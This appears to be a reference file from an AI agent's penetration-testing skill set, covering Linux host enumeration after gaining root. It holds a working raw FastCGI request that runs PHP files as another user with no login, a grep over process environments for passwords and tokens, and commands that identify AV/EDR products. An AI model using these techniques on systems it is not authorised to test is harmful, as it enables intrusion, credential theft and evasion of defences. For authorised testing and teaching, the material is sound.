
# Linux Host Gathering — Root-Stage Situational Awareness

Runs at root: gathers what the host is worth. Getting to root is `references/linux-privesc.md`; harvesting lives in `references/linux-cred-stores.md`; close-out in `references/linux-cleanup.md`.

**Family boundary**: `references/linux-privesc.md` covers getting to root —
this reference covers what you gather once you're there.
`references/linux-persistence.md` covers maintaining re-entry — this
reference does not plant persistence. Credential hunting in
`references/linux-privesc.md` is about finding creds to escalate with
(pre-elevation); credential harvesting in `references/linux-cred-stores.md`
is about dumping everything once elevated, for lateral movement and reporting.

## Contents

- **Host Gathering**

## Host Gathering

### System Identity

```bash
id
hostname
uname -a
cat /etc/os-release
uptime
```

### Network Position

```bash
ip a
ip route
ss -tlnp
ss -ulnp
arp -a
cat /etc/resolv.conf
cat /etc/hosts
```

Record each address of the host's own interfaces in its `addresses` (`record_map`), the prefix length allowed. A gateway,
a neighbour or a name server is another machine: a fact of this host names it.

### Users and Sessions

```bash
cat /etc/passwd | grep -v nologin | grep -v /bin/false
w
who
last -a | head -20
lastlog | grep -v "Never"
```

### Running Services and Processes

```bash
ps auxf
systemctl list-units --type=service --state=running
# Jobs and listeners
ss -tlnp     # what's listening: a 127.0.0.1 service owned by root is a target of its own
crontab -l   # root's cron
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
```

A service on loopback that runs work for the host (n8n, Jenkins, Airflow, Rundeck, a CI runner, an
internal admin API) is an execution context, often root's. Match each recovered credential's `use`
against these listeners before hunting files: an automation API key that can create a job or a
workflow with a command step runs commands as that service.

### PHP-FPM on loopback or a socket: code as the site's user

Worth a look from any shell, root or not.

**Assumption:** only the web server talks to PHP-FPM. FastCGI has no login: whoever can connect names the PHP file to run
and its settings, and the pool runs it as the pool's user.

**Signal:** `ss -tlnp` shows `127.0.0.1:9000` (or `9001`…), or `/run/php/*.sock` exists, and
`ps -eo user,args | grep '[p]hp-fpm: pool'` names a user you are not. An HTTP request to the port is dropped.

**Test:** one request for the ping page, which runs no PHP. In `bash` on the host:

```bash
ls -l /run/php/ /run/php-fpm/ 2>/dev/null          # a socket takes a connection only from whoever may write to it
s=/ping                                            # up to 103 characters
exec 3<>/dev/tcp/127.0.0.1/9000
printf '\1\1\0\1\0\10\0\0\0\1\0\0\0\0\0\0\1\4\0\1\0'"\\$(printf %o $((49+2*${#s})))"'\0\0\16\3REQUEST_METHODGET\13'"\\$(printf %o ${#s})"'SCRIPT_NAME%s\17'"\\$(printf %o ${#s})"'SCRIPT_FILENAME%s\1\4\0\1\0\0\0\0\1\5\0\1\0\0\0\0' "$s" "$s" >&3
timeout 3 cat <&3 | tr -d '\0'; exec 3>&-
```

To a socket the same `printf` goes into `nc -U /run/php/<POOL>.sock` in place of `>&3`. `pong`, or `File not found.` with
`Primary script unknown` where the pool has no ping page: it answers you with no login.
`s=/status`, where the pool has it, gives the pool's name and its request counts.

**Proof:** set `s` to a page of the site that only displays something (`/var/www/html/index.php`) and it comes back with
no web server in between: you chose the file, and `ps` says as whom it ran. Code of your own needs a `.php` file that
user can read: a marker file (`<?php echo stat('/proc/self')['uid'];`, since `get_current_user()` names the file's owner)
is a fixture behind a `state-change` gate.

**Leave the settings alone.** `PHP_VALUE` and `PHP_ADMIN_VALUE` in the request turn this into code with no file, and the
ready-made exploits use them, Gopherus's FastCGI template among them. The setting stays in the pool's worker after the
reply: every visitor that worker serves next gets your `auto_prepend_file` too, until the worker is replaced. It is a
`state-change` on the site and not on your request, undone only by a reload of the pool, which is root's.

**Not it:** `Permission denied` on the socket; a connection closed with no byte (`listen.allowed_clients`, or no FastCGI);
`Access denied.` (the file's extension is not one the pool runs); another product on 9000 that answers HTTP; a pool that
runs as the user you already are.

**Siblings:** the port published by a container or open to the network, the same test from the pod; the port reached by
a server's fetch: `skill_ref('web-injection-ssrf', 'schemes-escalation')`. As the new user:
`references/linux-privesc.md`, then the site's configuration for its credentials (`references/linux-cred-stores.md`).

### Installed Packages

```bash
# Debian/Ubuntu
dpkg -l | head -50

# RHEL/CentOS/Fedora
rpm -qa | head -50

# Check for specific tools of interest
which python3 gcc make docker kubectl ansible
```

### Mounted Filesystems and Shares

```bash
mount
df -h
cat /etc/fstab
showmount -e localhost 2>/dev/null
exportfs -v 2>/dev/null           # NFS exports from this host
smbstatus 2>/dev/null             # active SMB connections
```

### Container Detection

```bash
# Am I inside a container?
cat /proc/1/cgroup 2>/dev/null | grep -i docker
ls -la /.dockerenv 2>/dev/null
cat /proc/self/mountinfo | grep -i docker 2>/dev/null
cat /proc/self/mountinfo | grep -i kubepods 2>/dev/null
hostname     # container hostnames are often short random hex strings

# Is Docker/Podman running on this host?
docker ps 2>/dev/null
podman ps 2>/dev/null
ls -la /var/run/docker.sock 2>/dev/null
```

Any positive check above makes the container the first escalation surface: walk the escape checklist in
`skill_ref('containers-methodology', 'docker-fingerprint')` (mounts, socket, capabilities) before host privesc.

### AV / EDR Identification

```bash
ps aux | grep -iE 'falcon|sentinel|sophos|crowdstrike|carbon|cylance|defender|trend|eset|comodo|clam' | grep -v grep
systemctl list-units --type=service | grep -iE 'falcon|sentinel|sophos|crowdstrike|carbon|cylance'
ls /opt/CrowdStrike/ /opt/sentinelone/ /opt/sophos-av/ 2>/dev/null
```

### Environment Variables

```bash
env | sort
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE 'pass|key|token|secret|api' | sort -u
```

### Firewall

```bash
iptables -L -n -v
iptables -t nat -L -n
ip6tables -L -n 2>/dev/null
nft list ruleset 2>/dev/null
```
